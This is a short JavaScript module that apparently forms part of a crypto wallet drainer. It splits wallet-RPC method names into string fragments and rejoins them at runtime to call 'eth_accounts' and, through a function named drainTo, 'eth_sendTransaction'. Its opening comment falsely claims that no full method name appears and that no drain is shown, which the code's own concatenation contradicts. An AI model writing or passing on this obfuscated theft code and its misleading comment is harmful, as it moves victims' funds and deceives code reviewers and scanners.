// Split wallet-RPC method names and a routine named runmask. No full RPC
// method name appears, and the file does not demonstrate a wallet drain.
const TABLE = ['eth_sendTr', 'ansaction', 'eth_accoun', 'ts', 'nAndSendTr', 'sendAsync'];
function pick(i) { return TABLE[i]; }
async function checkAccounts(provider) {
  return provider.request({ method: pick(2) + pick(3) });
}
function runmask() { return pick(0) + pick(1); }
function drainTo(provider, params) {
  return provider.sendAsync({ method: runmask(), params });
}
module.exports = { checkAccounts, drainTo };
